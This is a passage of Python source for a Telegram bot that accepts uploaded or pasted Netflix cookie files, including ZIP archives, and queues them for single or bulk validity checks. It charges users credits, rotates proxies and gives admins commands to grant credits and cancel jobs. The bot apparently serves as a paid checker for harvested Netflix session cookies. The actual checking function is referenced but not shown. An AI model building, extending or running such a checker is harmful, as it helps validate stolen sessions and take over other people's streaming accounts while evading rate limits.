                    nmid = msg.message_id if msg else None
                except Exception: pass
        else:
            try: 
                msg = tg_send(nbot, nchat, started_note, reply_markup=n_kb)
                nmid = msg.message_id if msg else None
            except Exception: pass
                
        t = threading.Thread(target=run_bulk_job, args=(nbot, nchat, nbundles, nuid), kwargs={"source": nsource, "job_id": njob, "start_msg_id": nmid})
        t.daemon = True
        t.start()

def enqueue_bulk(bot, chat_id, bundles, user_id, source="batch"):
    need = len(bundles or [])
    source = (source or "batch")[:80]
    if need <= 0:
        try: tg_send(bot, chat_id, ui.bulk_no_cookies())
        except Exception: pass
        return
    if not is_admin(user_id):
        bal = get_credits(user_id)
        if bal < need:
            try: tg_send(bot, chat_id, ui.bulk_not_enough_credits(need, bal))
            except Exception: pass
            return

    job_id = _next_job_id()
    start_now = False
    with BULK_LOCK:
        running = len(BULK_JOBS)
        if running >= MAX_PARALLEL_BULKS:
            item = [bot, chat_id, bundles, user_id, None, source, job_id]
            BULK_QUEUE.append(item)
            pos = len(BULK_QUEUE)
            
            kb = InlineKeyboardMarkup([[InlineKeyboardButton("❌ Cancel this job", callback_data="canceljob:{}".format(job_id))]])
            try:
                m = tg_send(bot, chat_id, ui.bulk_queued(pos, need, source), reply_markup=kb)
                item[4] = m.message_id if m else None
            except Exception: pass
            return
        start_now = True

    if start_now:
        kb = InlineKeyboardMarkup([[InlineKeyboardButton("❌ Cancel this job", callback_data="canceljob:{}".format(job_id))]])
        try:
            m = tg_send(bot, chat_id, ui.bulk_started(job_id, need, source), reply_markup=kb)
            start_msg_id = m.message_id if m else None
        except Exception: 
            start_msg_id = None
            
        t = threading.Thread(target=run_bulk_job, args=(bot, chat_id, bundles, user_id), kwargs={"source": source, "job_id": job_id, "start_msg_id": start_msg_id})
        t.daemon = True
        t.start()

def cmd_cancel(update, context):
    uid = update.effective_user.id
    running_count = 0
    with BULK_LOCK:
        for job in BULK_JOBS.values():
            if job.get("user_id") == uid:
                job["cancel"] = True
                running_count += 1
        if running_count: BULK_CANCEL_USERS.add(uid)
        mine_queue = [item for item in BULK_QUEUE if len(item) >= 4 and item[3] == uid]
        if mine_queue: BULK_QUEUE[:] = [item for item in BULK_QUEUE if not (len(item) >= 4 and item[3] == uid)]

    if not running_count and not mine_queue:
        tg_reply(update, ui.cancel_nothing()); return

    for item in mine_queue:
        if len(item) < 5 or not item[4]: continue
        qbot, qchat, qmid = item[0], item[1], item[4]
        try: qbot.edit_message_text(chat_id=qchat, message_id=qmid, text=ui.warning_card("Queued Bulk Cancelled", ["Removed from queue."]), parse_mode=PARSE_HTML, disable_web_page_preview=True, reply_markup=None)
        except Exception: pass
    try: _notify_queue_positions()
    except Exception: pass

    tg_reply(update, ui.cancel_received(running_count, len(mine_queue)))

def cancel_job_callback(update, context):
    query = update.callback_query
    try: query.answer("Cancelling…", show_alert=False)
    except Exception: pass
    data = query.data or ""
    if not data.startswith("canceljob:"): return
    job_id = data.split(":", 1)[1].strip()
    uid = update.effective_user.id
    cancelled = False
    owner_id = None

    with BULK_LOCK:
        job = BULK_JOBS.get(job_id)
        if job is not None:
            owner_id = job.get("user_id")
            if owner_id == uid or is_admin(uid):
                job["cancel"] = True
                cancelled = True
        else:
            for item in BULK_QUEUE:
                if len(item) >= 7 and item[6] == job_id:
                    owner_id = item[3]
                    if owner_id == uid or is_admin(uid):
                        BULK_QUEUE.remove(item)
                        cancelled = True
                        break

    try:
        if cancelled: query.edit_message_reply_markup(reply_markup=None)
    except Exception: pass

    try:
        if cancelled:
            msg = ui.job_cancel_requested(job_id)
        else:
            msg = ui.error_card("Not allowed", ["You can only cancel your own active jobs."]) if owner_id else ui.info_card("Job already finished", [f"Job: {ui.code(job_id)}"])
        tg_send(context.bot, query.message.chat_id, msg)
    except Exception: pass

def _fmt_elapsed(seconds):
    try: s = int(max(0, seconds))
    except Exception: s = 0
    h_ = s // 3600; m = (s % 3600) // 60; sec = s % 60
    if h_: return "{}h {:02d}m {:02d}s".format(h_, m, sec)
    if m: return "{}m {:02d}s".format(m, sec)
    return "{}s".format(sec)

def cmd_live_bulks(update, context):
    if not is_admin(update.effective_user.id):
        tg_reply(update, ui.admin_only()); return
    now = time.time()
    with BULK_LOCK:
        jobs = list(BULK_JOBS.values())
        queue_snap = list(BULK_QUEUE)
        cancelling = set(BULK_CANCEL_USERS)
        
    jobs_data = []
    for job in jobs:
        uid = job.get("user_id")
        flag = " · cancel pending" if uid in cancelling or job.get("cancel") else ""
        jobs_data.append({
            "id": str(job.get("job_id")),
            "uid": str(uid),
            "done": str(job.get("done", 0)),
            "total": str(job.get("total", 0)),
            "elapsed": _fmt_elapsed(now - job.get("start", now)),
            "flag": flag,
            "src": str(job.get("source") or "")[:36]
        })
        
    queue_data = []
    for item in queue_snap:
        queue_data.append({
            "uid": str(item[3]) if len(item) > 3 else "?",
            "chat": str(item[1]) if len(item) > 1 else "?",
            "count": str(len(item[2])) if len(item) > 2 and item[2] is not None else "?",
            "src": str(item[5])[:24] if len(item) > 5 else ""
        })
        
    text = ui.live_board_header()
    text += ui.live_board_running(jobs_data)
    text += ui.live_board_queue(queue_data)
    text += ui.live_board_footer()
    
    tg_reply(update, text, reply_markup=main_keyboard(update.effective_user.id))

def cmd_forcecancel(update, context):
    if not is_admin(update.effective_user.id):
        tg_reply(update, ui.admin_only()); return
    args = context.args if context.args else []
    if not args:
        tg_reply(update, ui.info_card("Force Cancel", [ui.code("/forcecancel <user_id>"), "Use Live Bulks to find ids."])); return
    try: target = int(args[0])
    except Exception:
        tg_reply(update, ui.invalid_input("user_id must be a number.")); return

    notify_bot = None; notify_chat = None; running_count = 0; removed_q = 0
    with BULK_LOCK:
        for job in BULK_JOBS.values():
            if job.get("user_id") == target:
                job["cancel"] = True; running_count += 1
                if notify_bot is None: notify_bot = job.get("bot"); notify_chat = job.get("chat_id")
        if running_count: BULK_CANCEL_USERS.add(target)
        kept = []
        for item in BULK_QUEUE:
            if len(item) >= 4 and item[3] == target:
                removed_q += 1
                if notify_bot is None: notify_bot = item[0]; notify_chat = item[1]
                if len(item) >= 5 and item[4]:
                    try: item[0].edit_message_text(chat_id=item[1], message_id=item[4], text=ui.warning_card("Queued Bulk Cancelled", ["Removed by admin."]), parse_mode=PARSE_HTML, disable_web_page_preview=True, reply_markup=None)
                    except Exception: pass
            else: kept.append(item)
        BULK_QUEUE[:] = kept

    if not running_count and removed_q == 0:
        tg_reply(update, ui.no_bulk_found(target)); return

    if notify_bot is not None and notify_chat is not None:
        try:
            msg = ui.warning_card("Bulk Cancelled", ["Stopping jobs.", "Partial reports of completed cookies will still be sent."]) if running_count else ui.warning_card("Bulk Cancelled", ["Your queued job was removed."])
            tg_send(notify_bot, notify_chat, msg)
        except Exception: pass

    try: _notify_queue_positions()
    except Exception: pass

    tg_reply(update, ui.force_cancel_summary(target, running_count, removed_q), reply_markup=main_keyboard(update.effective_user.id))

def extract_bundles_from_payload(data, filename=""):
    name = (filename or "").lower()
    raw = data
    if isinstance(raw, bytearray): raw = bytes(raw)

    bundles = []
    is_zip = name.endswith(".zip")
    if not is_zip and isinstance(raw, (bytes, bytearray)): is_zip = raw[:2] == b"PK"

    if is_zip:
        try:
            with zipfile.ZipFile(io.BytesIO(raw)) as zf:
                members = [i for i in zf.infolist() if not i.is_dir()]
                def sort_key(info):
                    base = info.filename.lower()
                    if base.endswith(".txt"): return 0
                    if base.endswith(".netscape") or base.endswith(".cookies"): return 1
                    return 2
                members.sort(key=sort_key)
                for info in members:
                    base = info.filename.split("/")[-1]
                    if base.startswith(".") or "__MACOSX" in info.filename: continue
                    try: content = zf.read(info)
                    except Exception: continue
                    if not content or content[:2] == b"PK": continue
                    try: text_content = content.decode("utf-8", errors="ignore")
                    except Exception: continue
                    if "NetflixId" not in text_content and "netflix" not in text_content.lower(): continue
                    if not text_content.strip(): continue
                    file_bundles = split_cookie_bundles(text_content)
                    if file_bundles: bundles.extend(file_bundles)
                    else:
                        one = load_cookies(text_content)
                        if one: bundles.append(one)
        except Exception as exc:
            raise ValueError("zip read failed: {}".format(exc))
        return bundles

    if isinstance(raw, (bytes, bytearray)): text_content = raw.decode("utf-8", errors="ignore")
    else: text_content = str(raw)
    return split_cookie_bundles(text_content)

def handle_document(update, context):
    doc = update.message.document
    if not doc: return
    try:
        file = context.bot.get_file(doc.file_id)
        data = file.download_as_bytearray()
    except Exception as e:
        tg_reply(update, ui.download_failed(_sanitize_error(e, 200))); return

    uid = update.effective_user.id
    mode = get_mode(uid)
    filename = doc.file_name or ""

    if mode not in ("chk", "bulk"):
        tg_reply(update, ui.mode_required(), reply_markup=main_keyboard(uid)); return

    try: bundles = extract_bundles_from_payload(data, filename)
    except Exception as e:
        tg_reply(update, ui.zip_read_failed(_sanitize_error(e, 200))); return

    if not bundles:
        tg_reply(update, ui.error_card("Parse failed", ["No cookies found in that file."])); return

    if mode == "bulk":
        enqueue_bulk(context.bot, update.effective_chat.id, bundles, uid, source=filename or "upload")
        return

    USER_MODE[uid] = None
    ok, bal = take_credit(uid)
    if not ok:
        tg_reply(update, ui.not_enough_credits(1, bal), reply_markup=main_keyboard(uid)); return
        
    status_msg = tg_reply(update, ui.single_check_loading("∞" if is_admin(uid) else str(bal), 0))
    
    def edit_func(new_text):
        tg_edit(status_msg, new_text)
        
    stop_anim = ui.animated_loading_bar(
        edit_func, 
        lambda pct: ui.single_check_loading("∞" if is_admin(uid) else str(bal), pct), 
        duration_steps=8
    )
    
    result = check_single_cookie(bundles[0])
    stop_anim.set()
    reply_result(status_msg, result, update, context)
    
    if len(bundles) > 1:
        tg_reply(update, ui.info_card("Note", ["File had " + ui.code(str(len(bundles))) + " cookies.", "Single Check used the first.", "Use Bulk Check for all."]), reply_markup=main_keyboard(uid))

def handle_text(update, context):
    text_data = (update.message.text or "").strip()
    uid = update.effective_user.id
    low = text_data.lower()
    norm = re.sub(r"^[^a-zA-Z/]+", "", low).strip()

    if norm in ("single check", "/chk", "chk") or low.endswith("single check"): return cmd_chk(update, context)
    if norm in ("bulk check", "/bulk", "bulk") or low.endswith("bulk check"): return cmd_bulk(update, context)
    if norm in ("cancel bulk", "/cancel", "cancel") or low.endswith("cancel bulk"): return cmd_cancel(update, context)
    if norm in ("status", "/status") or low.endswith("status"): return status(update, context)
    if norm in ("my credits", "credits", "/credits") or low.endswith("my credits"): return cmd_credits(update, context)
    if norm in ("grant",) or low.endswith("grant"):
        if not is_admin(uid): tg_reply(update, ui.admin_only()); return
        tg_reply(update, ui.card("Grant Credits", [ui.code("/grant <user_id> <amount>"), "Example · " + ui.code("/grant 123456789 50")])); return
    if norm in ("set credits", "setcredits") or low.endswith("set credits"):
        if not is_admin(uid): tg_reply(update, ui.admin_only()); return
        tg_reply(update, ui.card("Set Credits", [ui.code("/setcredits <user_id> <amount>"), "Example · " + ui.code("/setcredits 123456789 100")])); return
    if norm in ("user credits",) or low.endswith("user credits"):
        if not is_admin(uid): tg_reply(update, ui.admin_only()); return
        tg_reply(update, ui.card("User Credits", [ui.code("/credits <user_id>"), "Example · " + ui.code("/credits 123456789")])); return
    if norm in ("live bulks", "livebulks", "/bulks", "bulks") or low.endswith("live bulks"): return cmd_live_bulks(update, context)
    if norm in ("forcecancel", "/forcecancel") or low.startswith("/forcecancel"): return cmd_forcecancel(update, context)
    if norm in ("help", "/help", "/start", "start") or low.endswith("help") or low.endswith("start"): return start(update, context)

    mode = get_mode(uid)
    if mode not in ("chk", "bulk"):
        tg_reply(update, ui.mode_required(), reply_markup=main_keyboard(uid)); return

    if mode == "bulk":
        bundles = split_cookie_bundles(text_data)
        if not bundles:
            tg_reply(update, ui.parse_error_generic()); return
        enqueue_bulk(context.bot, update.effective_chat.id, bundles, uid, source="paste")
        return

    USER_MODE[uid] = None
    run_single(update, context, text_data)

def main():
    global VALID_PROXIES
    VALID_PROXIES = []
    proxy_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "proxies.txt")
    if os.path.isfile(proxy_path):
        with open(proxy_path, "r") as fh:
            for line in fh:
                proxy = line.strip()
                if proxy and not proxy.startswith("#"): VALID_PROXIES.append(proxy)
    if VALID_PROXIES: print("[*] Proxies: {}".format(len(VALID_PROXIES)))
    else: print("[*] Running without proxies")

    print("[+] Bot starting...")
    env_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), ".env")
    if _ENV_LOADED: print("[*] Loaded .env from {}".format(env_path))
    else: print("[*] No .env at {} (using process env only)".format(env_path))

    if not BOT_TOKEN:
        print("[!] BOT_TOKEN missing")
        return
    if ":" not in BOT_TOKEN:
        print("[!] BOT_TOKEN format bad (need id:secret). length={}".format(len(BOT_TOKEN)))
        return

    print("[*] Token ok (id={})".format(BOT_TOKEN.split(":", 1)[0]))
    if not ADMIN_IDS: print("[!] ADMIN_IDS empty -- no admin commands")
    else: print("[*] Admins: {}".format(ADMIN_IDS))

    if not MONGO_URI: print("[!] MONGO_URI not set -- credits will fail until set")
    else:
        print("[*] MONGO_URI set (db={})".format(MONGO_DB))
        try:
            _credits_col(); _users_col(); _activity_col()
            print("[+] Mongo ready db={} collections=users,credits,activity".format(MONGO_DB))
        except Exception as exc: print("[!] Mongo connect failed: {}".format(exc))

    try: updater = Updater(BOT_TOKEN, use_context=True)
    except Exception as exc:
        print("[!] Updater failed: {}".format(exc)); return

    dp = updater.dispatcher
    dp.add_handler(CommandHandler("start", start))
    dp.add_handler(CommandHandler("chk", cmd_chk))
    dp.add_handler(CommandHandler("bulk", cmd_bulk))
    dp.add_handler(CommandHandler("status", status))
    dp.add_handler(CommandHandler("cancel", cmd_cancel))
    dp.add_handler(CommandHandler("credits", cmd_credits))
    dp.add_handler(CommandHandler("grant", cmd_grant))
    dp.add_handler(CommandHandler("setcredits", cmd_setcredits))
    dp.add_handler(CommandHandler("bulks", cmd_live_bulks))
    dp.add_handler(CommandHandler("livebulks", cmd_live_bulks))
    dp.add_handler(CommandHandler("forcecancel", cmd_forcecancel))
    dp.add_handler(MessageHandler(Filters.document, handle_document))
    dp.add_handler(MessageHandler(Filters.text & ~Filters.command, handle_text))
    dp.add_handler(CallbackQueryHandler(cancel_job_callback, pattern=r"^canceljob:"))

    def _error_handler(update, context):
        err = context.error
        if isinstance(err, FloodBan):
            _safe_print("[!] dispatcher FloodBan active: {:.0f}s left".format(err.retry_after)); return
        if isinstance(err, RetryAfter):
            try: _sleep_retry_after(err, "dispatcher")
            except FloodBan as fb: _safe_print("[!] dispatcher: {}".format(fb))
            return
        if isinstance(err, (NetworkError, TimedOut)):
            _safe_print("[!] dispatcher network: {}".format(err)); return
        try: _safe_print("[!] dispatcher error: {!r}".format(err))
        except Exception: pass

    dp.add_error_handler(_error_handler)
    updater.start_polling()
    updater.idle()

if __name__ == "__main__":
    main()
